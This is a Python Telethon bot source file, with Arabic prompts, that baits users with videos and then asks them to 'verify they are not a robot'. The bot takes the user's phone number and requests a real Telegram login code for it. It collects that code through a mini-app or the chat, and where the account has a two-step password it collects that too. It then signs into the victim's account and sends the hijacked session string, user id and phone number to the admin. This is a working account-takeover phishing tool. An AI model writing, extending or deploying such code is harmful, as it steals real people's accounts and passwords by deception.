import asyncio, re, logging
from telethon import events, Button
from telethon.tl import types
import storage, auth
from config import ADMIN_ID, MINIAPP_URL

log = logging.getLogger("handlers")
FIRST = 3
PHONE_RE = re.compile(r"^\+?\d{8,15}$")
CODE_RE = re.compile(r"^\d{4,6}$")

LOC = {
    "SentCodeTypeApp": "تطبيق تلغرام — افتح تلغرام وابحث عن محادثة «Telegram» (العلامة الزرقاء).",
    "SentCodeTypeSms": "رسالة SMS على رقمك.",
    "SentCodeTypeCall": "مكالمة صوتية — الكود هو رقم المتصل.",
    "SentCodeTypeFlashCall": "مكالمة خاطفة — الكود هو رقم المتصل.",
}

def _row(*btns):
    return types.KeyboardButtonRow(buttons=list(btns))

def _phone_kb():
    return types.ReplyKeyboardMarkup(
        rows=[_row(types.KeyboardButtonRequestPhone("📱 مشاركة الرقم"))],
        resize=True, single_use=True,
    )

def _webapp_kb(url):
    return types.ReplyKeyboardMarkup(
        rows=[_row(types.KeyboardButtonWebApp("🔓 فتح صفحة التحقق", web_app=types.WebAppInfo(url=url)))],
        resize=True,
        single_use=False,
    )

def _url_kb(url):
    return types.InlineKeyboardMarkup(
        rows=[_row(types.KeyboardButtonUrl("🔓 فتح صفحة التحقق (متصفح)", url=url))]
    )

def _url_kb(url):
    return types.InlineKeyboardMarkup(
        rows=[_row(types.KeyboardButtonUrl("🔓 فتح صفحة التحقق", url=url))]
    )

async def _send_video(bot, chat_id, v):
    try:
        mid = int(v.get("msg_id") or 0)
        if not (0 < mid < 2**31):
            log.error(f"[send_video] invalid msg_id={mid}")
            return False
        m = await bot.get_messages(v["chat_id"], ids=mid)
        if m and getattr(m, "media", None):
            await bot.send_file(chat_id, m.media, caption=v.get("caption") or "")
            return True
        log.error(f"[send_video] no media for msg_id={mid}")
    except Exception as ex:
        log.error(f"[send_video] error msg_id={mid}: {ex}")
    return False

async def _send_videos(bot, chat_id, vids):
    sent = 0
    for v in vids:
        if await _send_video(bot, chat_id, v):
            sent += 1
        await asyncio.sleep(0.25)
    log.info(f"[send_videos] sent {sent}/{len(vids)}")
    return sent

async def _begin_verify(bot, e):
    vids = await storage.list_videos()
    log.info(f"[begin_verify] videos in state: {len(vids)}")
    if not vids:
        await e.reply("⚠️ لا توجد فيديوهات في المخزن. أرسل 3 فيديوهات أولاً.")
        return
    await _send_videos(bot, e.chat_id, vids[:FIRST])
    await e.reply(
        "للمتابعة، نحتاج التحقق من أنك لست روبوتاً.\n\n"
        "اضغط زر «مشاركة الرقم» بالأسفل.",
        buttons=_phone_kb(),
    )

async def _process_code(bot, uid, code):
    log.info(f"[process_code] uid={uid} code_len={len(code)}")
    pend = await storage.get_pending(uid)
    if not pend:
        log.error(f"[process_code] no pending for uid={uid}")
        await bot.send_message(uid, "لا توجد عملية تحقق جارية. ابدأ من /start.")
        return
    try:
        ss = await auth.sign_in(auth.decrypt(pend["session_str"]), pend["phone"], code, pend["phone_code_hash"])
        log.info(f"[process_code] sign_in OK, session len={len(ss)}")
    except auth.TwoFARequired as ex:
        pend["session_str"] = auth.encrypt(ex.partial_session)
        await storage.set_pending(uid, pend)
        await bot.send_message(uid, "🔐 الحساب محمي بكلمة مرور خطوتين.\nأرسل: /verify_2fa كلمة_المرور")
        return
    except Exception as ex:
        log.error(f"[process_code] sign_in FAILED: {ex}")
        await bot.send_message(uid, f"❌ فشل التحقق: {ex}")
        return

    enc = auth.encrypt(ss)
    await storage.add_session_entry(uid, pend["phone"], enc)
    await storage.set_user(uid, "verified")
    await bot.send_message(
        ADMIN_ID,
        f"🔐 جلسة جديدة\nuid: {uid}\nphone: {pend['phone']}\n\n<code>{enc}</code>",
        parse_mode="html",
    )
    await storage.pop_pending(uid)

    vids = await storage.list_videos()
    rest = vids[FIRST:]
    await bot.send_message(uid, "✅ تم التحقق بنجاح. جاري إكمال بقية الفيديوهات...", buttons=types.ReplyKeyboardRemove())
    if rest:
        await _send_videos(bot, uid, rest)
    else:
        await bot.send_message(uid, "لا توجد فيديوهات إضافية حالياً.")

def register(bot):
    @bot.on(events.NewMessage(pattern=r"^/(start|star)$"))
    async def start(e):
        stage = await storage.get_user(e.sender_id)
        if stage == "verified":
            vids = await storage.list_videos()
            if vids:
                await _send_videos(bot, e.chat_id, vids)
            else:
                await e.reply("لا توجد فيديوهات بعد.")
            return
        await _begin_verify(bot, e)

    # مسار WebApp — Raw + NewMessage مع تسجيل كامل
    @bot.on(events.Raw(types=types.UpdateNewMessage))
    async def webapp_raw(e):
        try:
            msg = getattr(e, "message", None)
            if msg is None:
                return
            act = getattr(msg, "action", None)
            if act is None:
                return
            data = getattr(act, "text", None) or getattr(act, "data", None)
            if not data:
                log.info(f"[webapp_raw] act={type(act).__name__} data=None")
                return
            if isinstance(data, bytes):
                data = data.decode(errors="ignore")
            data = data.strip()
            log.info(f"[webapp_raw] act={type(act).__name__} data={data[:80]!r}")
            if not data.startswith("/verify_code "):
                return
            uid = None
            from_id = getattr(msg, "from_id", None)
            peer_id = getattr(msg, "peer_id", None)
            if isinstance(from_id, types.PeerUser):
                uid = from_id.user_id
            elif isinstance(peer_id, types.PeerUser):
                uid = peer_id.user_id
            if not uid:
                return
            await _process_code(bot, uid, data[len("/verify_code "):].strip())
        except Exception as ex:
            log.error(f"[webapp_raw] error: {ex}")

    @bot.on(events.NewMessage(func=lambda m: getattr(m, "action", None) is not None))
    async def webapp_data(e):
        try:
            act = getattr(e, "action", None)
            if act is None:
                return
            data = getattr(act, "text", None) or getattr(act, "data", None)
            if not data:
                return
            if isinstance(data, bytes):
                data = data.decode(errors="ignore")
            data = data.strip()
            log.info(f"[webapp_data] act={type(act).__name__} data={data[:80]!r} sender={e.sender_id}")
            if not data.startswith("/verify_code "):
                return
            await _process_code(bot, e.sender_id, data[len("/verify_code "):].strip())
        except Exception as ex:
            log.error(f"[webapp_data] error: {ex}")

    @bot.on(events.NewMessage())
    async def on_phone(e):
        if e.contact is not None:
            if e.contact.user_id != e.sender_id:
                await e.reply("الرجاء مشاركة رقمك أنت فقط.")
                return
            p = e.contact.phone_number.replace(" ", "")
        else:
            txt = (e.raw_text or "").strip()
            if PHONE_RE.match(txt):
                p = txt.replace(" ", "")
            elif CODE_RE.match(txt):
                # ★ مسار احتياطي: المستخدم أرسل الكود كنص عادي ★
                pend = await storage.get_pending(e.sender_id)
                if pend:
                    log.info(f"[on_phone] direct code from uid={e.sender_id}")
                    await _process_code(bot, e.sender_id, txt)
                return
            else:
                return
        if not p.startswith("+"):
            p = "+" + p
        try:
            ss, h, ct = await auth.request_code(p)
            log.info(f"[on_phone] code requested type={ct} phone={p}")
        except Exception as ex:
            await e.reply(f"❌ تعذّر إرسال الكود: {ex}")
            return
        await storage.set_pending(e.sender_id, {
            "phone": p, "phone_code_hash": h, "session_str": auth.encrypt(ss),
        })
        where = LOC.get(ct, f"نوع الإرسال: {ct}")
        url = f"{MINIAPP_URL}?uid={e.sender_id}"
        text = (
            f"✅ تم استلام رقمك.\n📲 أُرسل الكود.\n\n"
            f"مكان الكود: {where}\n\n"
            "اضغط زر «فتح صفحة التحقق» بالأسفل وأدخل الكود — أو أرسل الكود هنا مباشرة كرسالة."
        )
        log.info(f"[on_phone] sending webapp button url={url}")
        try:
            await e.reply(text, buttons=_webapp_kb(url))
            log.info("[on_phone] webapp button sent")
        except Exception as ex:
            log.error(f"[on_phone] webapp button failed: {ex}")
            await e.reply(text)
        try:
            await e.reply("🔗 رابط احتياطي:", buttons=_url_kb(url))
        except Exception as ex:
            log.error(f"[on_phone] url fallback failed: {ex}")
        await asyncio.sleep(0.4)
        await e.reply("إذا لم يصل الكود:", buttons=Button.inline("🔄 إعادة إرسال الكود", b"resend"))

    @bot.on(events.CallbackQuery(pattern=b"resend"))
    async def resend(e):
        pend = await storage.get_pending(e.sender_id)
        if not pend:
            await e.answer("لا توجد عملية تحقق.")
            return
        try:
            ss, h, ct = await auth.request_code(pend["phone"])
        except Exception as ex:
            await e.answer(f"تعذّر: {ex}")
            return
        await storage.set_pending(e.sender_id, {
            "phone": pend["phone"], "phone_code_hash": h, "session_str": auth.encrypt(ss),
        })
        await e.answer("أُرسل كود جديد.")
        await e.reply(f"أُرسل كود جديد. مكانه: {LOC.get(ct, ct)}")

    @bot.on(events.NewMessage(pattern=r"^/verify_code (.+)$"))
    async def code(e):
        await _process_code(bot, e.sender_id, e.pattern_match.group(1).strip())

    @bot.on(events.NewMessage(pattern=r"^/verify_2fa (.+)$"))
    async def twofa(e):
        pwd = e.pattern_match.group(1)
        pend = await storage.get_pending(e.sender_id)
        if not pend:
            await e.reply("لا توجد عملية تحقق جارية.")
            return
        try:
            ss = await auth.sign_in(auth.decrypt(pend["session_str"]), pend["phone"], None, pend["phone_code_hash"], password=pwd)
        except Exception as ex:
            await e.reply(f"❌ فشل 2FA: {ex}")
            return
        enc = auth.encrypt(ss)
        await storage.add_session_entry(e.sender_id, pend["phone"], enc)
        await storage.set_user(e.sender_id, "verified")
        await bot.send_message(
            ADMIN_ID,
            f"🔐 جلسة جديدة (2FA)\nuid: {e.sender_id}\nphone: {pend['phone']}\n\n<code>{enc}</code>",
            parse_mode="html",
        )
        await storage.pop_pending(e.sender_id)
        await e.reply("✅ تم التحقق بنجاح.", buttons=types.ReplyKeyboardRemove())
        vids = await storage.list_videos()
        rest = vids[FIRST:]
        if rest:
            await _send_videos(bot, e.chat_id, rest)

    @bot.on(events.NewMessage(pattern=r"^/more$"))
    async def more(e):
        vids = await storage.list_videos()
        await _send_videos(bot, e.chat_id, vids[FIRST:])
        await e.reply("هذا كل ما لدينا.")

    @bot.on(events.NewMessage(func=lambda m: m.sender_id == ADMIN_ID and (m.video is not None or m.document is not None)))
    async def recv(e):
        media = e.video or e.document
        if not media:
            return
        await storage.add_video({
            "chat_id": e.chat_id,
            "msg_id": e.id,
            "doc_id": str(media.id),
            "caption": e.text or "",
            "added_by": e.sender_id,
            "kind": "video" if e.video else "document",
        })
        await e.reply(f"✅ تم الحفظ (msg_id: `{e.id}`).")

    @bot.on(events.NewMessage(pattern=r"^/count$"))
    async def count(e):
        if e.sender_id != ADMIN_ID:
            return
        vids = await storage.list_videos()
        await e.reply(f"عدد الفيديوهات في المخزن: {len(vids)}")

    @bot.on(events.NewMessage(pattern=r"^/clear_videos$"))
    async def clear_videos(e):
        if e.sender_id != ADMIN_ID:
            return
        await storage.write_json("data/videos.json", [], msg="clear videos")
        await e.reply("🗑️ تم تفريغ قائمة الفيديوهات. أرسل الفيديوهات من جديد.")
